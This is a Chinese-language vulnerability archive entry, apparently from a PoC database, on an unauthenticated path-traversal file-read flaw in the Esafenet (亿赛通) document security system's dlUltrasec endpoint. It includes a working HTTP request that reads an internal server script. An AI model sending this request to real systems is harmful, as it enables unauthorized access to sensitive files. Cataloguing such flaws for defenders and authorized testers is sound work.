---
title: 亿赛通电子文档安全管理系统dlUltrasec文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2025-09-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10109.html
biupoc_url: https://poc.biu.life/ti/QIvzjeXdIlbzBGowDfM0nJIrsH3oTa_91DdEEnFlTlsR17ETHrVBSiaCoEbbnlaer1HfwrDDH1aGkTNOWJw7kmSriQ1VwSFwQDKqDwPdEOwdOWDBqcGA8pNyTe67Hg
references:
- https://github.com/y1ong/blog-timeline/issues/333
- https://www.aqtd.com/nd.jsp?id=5567
- https://y4tacker.github.io/2023/12/13/year/2023/12/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E6%B5%85%E6%9E%90/
- https://blog.csdn.net/zkaqlaoniao/article/details/135262103
- https://cn-sec.com/archives/2372549.html
- https://zone.ci/aliyun/ali_highrisk/245562.html
- https://avd.aliyun.com/high-risk/list?page=9
---

# 亿赛通电子文档安全管理系统dlUltrasec文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QIvzjeXdIlbzBGowDfM0nJIrsH3oTa_91DdEEnFlTlsR17ETHrVBSiaCoEbbnlaer1HfwrDDH1aGkTNOWJw7kmSriQ1VwSFwQDKqDwPdEOwdOWDBqcGA8pNyTe67Hg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统dlUltrasec接口存在文件读取漏洞，未经身份验证的攻击者利用此漏洞获取系统内部敏感文件信息，导致系统处于极不安全的状态。

## PoC

```http
GET /linuxUpdate/dlUltrasec?path=../../../../../../../../../esafenet/fileServer/fileServer.sh&type=1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_亿赛通电子文档安全管理系统dlultrasec文件读取漏洞.http`](../../pocs/2025/2025_亿赛通电子文档安全管理系统dlultrasec文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10109.html
- https://github.com/y1ong/blog-timeline/issues/333
- https://www.aqtd.com/nd.jsp?id=5567
- https://y4tacker.github.io/2023/12/13/year/2023/12/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E6%B5%85%E6%9E%90/
- https://blog.csdn.net/zkaqlaoniao/article/details/135262103
- https://cn-sec.com/archives/2372549.html
- https://zone.ci/aliyun/ali_highrisk/245562.html
- https://avd.aliyun.com/high-risk/list?page=9
